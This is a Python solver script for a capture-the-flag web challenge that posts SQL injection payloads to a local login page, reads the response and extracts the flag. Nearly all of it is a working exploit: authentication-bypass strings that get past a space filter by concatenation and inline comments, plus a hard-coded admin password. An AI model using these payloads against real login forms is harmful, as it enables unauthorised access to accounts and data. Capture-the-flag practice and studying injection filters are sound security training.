#!/usr/bin/env python3
"""
SQL Injection Solver for King Webtech CTF Challenge
Demonstrates multiple bypass techniques for the space filter
"""

import requests

# Target URL
BASE_URL = "http://localhost:5000"
LOGIN_URL = f"{BASE_URL}/login"

def test_payload(username, password, description):
    """Test a SQL injection payload"""
    print(f"\n{'='*60}")
    print(f"Testing: {description}")
    print(f"Username: {username}")
    print(f"Password: {password}")
    print(f"{'='*60}")
    
    session = requests.Session()
    
    # Attempt login
    response = session.post(LOGIN_URL, data={
        'username': username,
        'password': password
    }, allow_redirects=True)
    
    # Check result
    if 'THPCTF{' in response.text:
        print("✅ SUCCESS! Flag found in response:")
        # Extract flag
        import re
        flag_match = re.search(r'THPCTF\{[^}]+\}', response.text)
        if flag_match:
            print(f"🚩 FLAG: {flag_match.group(0)}")
        return True
    elif 'tidak mengenal mu' in response.text:
        print("⚠️  Logged in as regular user (not admin)")
        return False
    elif 'Spasi terdeteksi' in response.text:
        print("❌ BLOCKED by space filter")
        return False
    elif 'Login gagal' in response.text:
        print("❌ Login failed")
        return False
    else:
        print("❓ Unknown result")
        return False

def main():
    print("""
    ╔══════════════════════════════════════════════════════════╗
    ║  King Webtech CTF Challenge - SQL Injection Solver      ║
    ║  Demonstrating Space Filter Bypass Techniques           ║
    ╚══════════════════════════════════════════════════════════╝
    """)
    
    # Test cases
    test_cases = [
        # This should be blocked by space filter
        ("admin' OR '1'='1' -- ", "anything", "Basic SQLi with spaces (BLOCKED)"),
        
        # These should work
        ("admin'OR'1'='1'--+", "anything", "SQLi without spaces - concatenated"),
        ("admin'/**/OR/**/'1'='1'/**/--+", "anything", "SQLi with comment-based bypass"),
        ("admin'--+", "anything", "Simple comment bypass"),
        ("'OR'1'='1'--+", "anything", "Always true condition"),
        
        # Direct admin login
        ("admin", "FaUzAANJuara1LKS", "Direct admin credentials"),
    ]
    
    successful = 0
    for username, password, description in test_cases:
        if test_payload(username, password, description):
            successful += 1
    
    print(f"\n{'='*60}")
    print(f"Results: {successful}/{len(test_cases)} successful")
    print(f"{'='*60}\n")

if __name__ == "__main__":
    main()
